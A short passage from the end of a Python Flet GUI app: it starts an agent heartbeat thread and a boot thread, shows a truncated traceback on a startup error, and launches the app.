            threading.Thread(target=AGENT.heartbeat, daemon=True).start()
        except Exception:
            status.value = "boot error"
            body.value = traceback.format_exc(limit=2)[-400:]
            page.update()

    threading.Thread(target=boot, daemon=True).start()


if __name__ == "__main__":
    runner = getattr(ft, "run", None) or ft.app
    runner(main)
